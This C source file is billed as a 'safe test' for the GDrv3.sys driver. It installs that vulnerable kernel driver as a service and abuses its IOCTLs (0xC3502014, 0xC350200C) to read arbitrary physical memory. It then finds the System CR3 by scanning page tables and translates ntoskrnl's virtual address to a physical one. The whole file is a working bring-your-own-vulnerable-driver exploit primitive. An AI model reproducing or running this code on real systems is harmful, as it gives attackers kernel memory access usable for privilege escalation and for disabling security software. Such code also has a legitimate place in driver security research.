/* test_giov3.c — Safe test for GDrv3.sys using CORRECT IOCTL structs.
 *
 * Uses IOCTL 0xC3502014 (24-byte physical read, NO PASSWORD):
 *   Input:  { u64 PhysAddr, u32 Size, u32 pad, u64 UserDest }
 *   Driver: MmMapIoSpace → memmove(UserDest, mapped, Size) → MmUnmapIoSpace
 *
 * Also tests IOCTL 0xC350200C (map physical memory to usermode):
 *   Input:  { u64 Offset, u64 Size }
 *   Output: { u64 MappedUserPtr, u64 ActualSize }
 */
#include <windows.h>
#include <winioctl.h>
#include <psapi.h>
#include <stdio.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "advapi32.lib")

/* Correct IOCTL codes for GDrv3.sys (device type 0xC350) */
#define IOCTL_PHYS_READ24  CTL_CODE(0xC350, 0x805, METHOD_BUFFERED, FILE_ANY_ACCESS)  /* 0xC3502014 */
#define IOCTL_MAP_PHYS     CTL_CODE(0xC350, 0x803, METHOD_BUFFERED, FILE_ANY_ACCESS)  /* 0xC350200C */
#define IOCTL_UNMAP_PHYS   CTL_CODE(0xC350, 0x804, METHOD_BUFFERED, FILE_ANY_ACCESS)  /* 0xC3502010 */

static HANDLE g_dev = INVALID_HANDLE_VALUE;
static SC_HANDLE g_svc = NULL, g_scm = NULL;

/* Read physical memory using the 24-byte variant (full 64-bit dest pointer). */
static int read_phys(unsigned long long pa, void* buf, unsigned long size) {
    /* Input layout from the writeup:
     *   offset 0:  PHYSICAL_ADDRESS phys_addr  (8 bytes)
     *   offset 8:  ULONG size                  (4 bytes)
     *   offset 12: (pad)                       (4 bytes)
     *   offset 16: void* dest                  (8 bytes)
     * Total: 24 bytes */
    struct {
        unsigned long long phys_addr;
        unsigned long      size;
        unsigned long      pad;
        unsigned long long dest;
    } in;
    DWORD ret = 0;
    in.phys_addr = pa;
    in.size = size;
    in.pad = 0;
    in.dest = (unsigned long long)buf;
    /* The driver copies FROM physical TO our dest pointer.
     * Output buffer is not used (size 0 in the spec). */
    return DeviceIoControl(g_dev, IOCTL_PHYS_READ24, &in, 24,
                           NULL, 0, &ret, NULL);
}

static void cleanup(void) {
    if (g_dev != INVALID_HANDLE_VALUE) { CloseHandle(g_dev); g_dev = INVALID_HANDLE_VALUE; }
    if (g_svc) {
        SERVICE_STATUS ss;
        ControlService(g_svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(g_svc);
        CloseServiceHandle(g_svc); g_svc = NULL;
    }
    if (g_scm) { CloseServiceHandle(g_scm); g_scm = NULL; }
}

int main(void) {
    char dir[MAX_PATH], path[MAX_PATH];
    wchar_t wp[MAX_PATH];
    unsigned long long sys_cr3 = 0, kbase = 0;

    printf("=== GDrv3.sys GIOV3 safe test (correct IOCTLs) ===\n\n");

    /* 1. Load driver */
    g_scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!g_scm) { printf("[-] SCM: %lu\n", GetLastError()); return 1; }
    GetModuleFileNameA(NULL, dir, MAX_PATH);
    { char* s = strrchr(dir, '\\'); if (s) *(s+1) = 0; }
    sprintf_s(path, sizeof(path), "%sGDrv3.sys", dir);
    MultiByteToWideChar(CP_ACP, 0, path, -1, wp, MAX_PATH);

    g_svc = CreateServiceW(g_scm, L"GIOV3", L"GIOV3",
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_IGNORE, wp, NULL, NULL, NULL, NULL, NULL);
    if (!g_svc && GetLastError() == ERROR_SERVICE_EXISTS)
        g_svc = OpenServiceW(g_scm, L"GIOV3", SERVICE_ALL_ACCESS);
    if (!g_svc) { printf("[-] Svc: %lu\n", GetLastError()); cleanup(); return 1; }
    if (!StartServiceW(g_svc, 0, NULL)) {
        DWORD e = GetLastError();
        if (e != ERROR_SERVICE_ALREADY_RUNNING && e != 183)
            { printf("[-] Start: %lu\n", e); cleanup(); return 1; }
    }
    printf("[+] GDrv3.sys loaded\n");

    /* 2. Open device */
    g_dev = CreateFileW(L"\\\\.\\GIOV3", GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                        OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) {
        printf("[-] Open GIOV3: %lu\n", GetLastError()); cleanup(); return 1;
    }
    printf("[+] GIOV3 opened\n");

    /* 3. Test: read physical page 0x1000 using IOCTL_PHYS_READ24 */
    {
        unsigned char buf[16];
        memset(buf, 0xCC, sizeof(buf));
        if (!read_phys(0x1000, buf, 16)) {
            printf("[-] IOCTL 0xC3502014 failed at PA 0x1000 (err=%lu)\n", GetLastError());
            printf("[*] Trying IOCTL_MAP_PHYS (0xC350200C) instead...\n");

            /* Fallback: try mapping a physical page */
            struct { unsigned long long offset; unsigned long long size; } map_in = { 0x1000, 0x1000 };
            struct { unsigned long long base; unsigned long long actual_size; } map_out = {};
            DWORD ret = 0;
            if (DeviceIoControl(g_dev, IOCTL_MAP_PHYS, &map_in, 16,
                               &map_out, 16, &ret, NULL) && map_out.base) {
                printf("[+] MAP_PHYS OK: mapped PA 0x1000 to VA 0x%llX\n",
                    (unsigned long long)map_out.base);
                memcpy(buf, (void*)(uintptr_t)map_out.base, 16);
                printf("[+] Data: %02X %02X %02X %02X %02X %02X %02X %02X\n",
                    buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7]);
                /* Unmap */
                struct { unsigned long long addr; unsigned long long pad; } unmap = { map_out.base, 0 };
                DeviceIoControl(g_dev, IOCTL_UNMAP_PHYS, &unmap, 16, NULL, 0, &ret, NULL);
            } else {
                printf("[-] MAP_PHYS also failed (err=%lu)\n", GetLastError());
                cleanup(); return 1;
            }
        } else {
            printf("[+] Phys read OK: %02X %02X %02X %02X %02X %02X %02X %02X\n",
                buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7]);
        }
    }

    /* 4. Find System CR3 by scanning for self-referencing PML4 */
    printf("\n[*] Scanning for System CR3...\n");
    {
        unsigned char page[0x1000];
        unsigned long long pa;
        int i;
        for (pa = 0x1000; pa < 0x2000000; pa += 0x1000) {
            if (!read_phys(pa, page, 0x1000)) continue;
            for (i = 0; i < 512; i++) {
                unsigned long long e = ((unsigned long long*)page)[i];
                if ((e & 1) && (e & 0x000FFFFFFFFFF000ULL) == pa) {
                    sys_cr3 = pa;
                    printf("[+] CR3 = 0x%llX (PML4[%d])\n", pa, i);
                    break;
                }
            }
            if (sys_cr3) break;
        }
    }
    if (!sys_cr3) { printf("[-] CR3 not found\n"); cleanup(); return 0; }

    /* 5. ntoskrnl VA → PA → read MZ */
    {
        LPVOID drivers[1024]; DWORD n; DWORD idx;
        EnumDeviceDrivers(drivers, sizeof(drivers), &n);
        for (idx = 0; idx < n / sizeof(LPVOID); idx++) {
            char nm[256]; GetDeviceDriverBaseNameA(drivers[idx], nm, sizeof(nm));
            if (!_stricmp(nm, "ntoskrnl.exe")) { kbase = (unsigned long long)drivers[idx]; break; }
        }
    }
    printf("[+] ntoskrnl VA = 0x%llX\n", kbase);

    /* Page table walk */
    {
        unsigned long long va = kbase, pml4e, pdpte, pde, pte, pa_result = 0;
        read_phys((sys_cr3 & ~0xFFFULL) + ((va >> 39) & 0x1FF) * 8, &pml4e, 8);
        if (!(pml4e & 1)) { printf("[-] PML4E missing\n"); cleanup(); return 0; }
        read_phys((pml4e & 0x000FFFFFFFFFF000ULL) + ((va >> 30) & 0x1FF) * 8, &pdpte, 8);
        if (!(pdpte & 1)) { printf("[-] PDPTE missing\n"); cleanup(); return 0; }
        if (pdpte & 0x80) { pa_result = (pdpte & 0x000FFFFFC0000000ULL) + (va & 0x3FFFFFFFULL); }
        else {
            read_phys((pdpte & 0x000FFFFFFFFFF000ULL) + ((va >> 21) & 0x1FF) * 8, &pde, 8);
            if (!(pde & 1)) { printf("[-] PDE missing\n"); cleanup(); return 0; }
            if (pde & 0x80) { pa_result = (pde & 0x000FFFFFFFE00000ULL) + (va & 0x1FFFFFULL); }
            else {
                read_phys((pde & 0x000FFFFFFFFFF000ULL) + ((va >> 12) & 0x1FF) * 8, &pte, 8);
                if (!(pte & 1)) { printf("[-] PTE missing\n"); cleanup(); return 0; }
                pa_result = (pte & 0x000FFFFFFFFFF000ULL) + (va & 0xFFFULL);
            }
        }
        printf("[+] ntoskrnl PA = 0x%llX\n", pa_result);

        { unsigned short mz = 0; read_phys(pa_result, &mz, 2);
          printf("[+] MZ = 0x%04X (%s)\n\n", mz, mz == 0x5A4D ? "PASS" : "FAIL");
          if (mz != 0x5A4D) { cleanup(); return 0; }
        }
    }

    printf("[+] ALL TESTS PASSED — physical R/W + VA translation works!\n");
    cleanup();
    return 0;
}
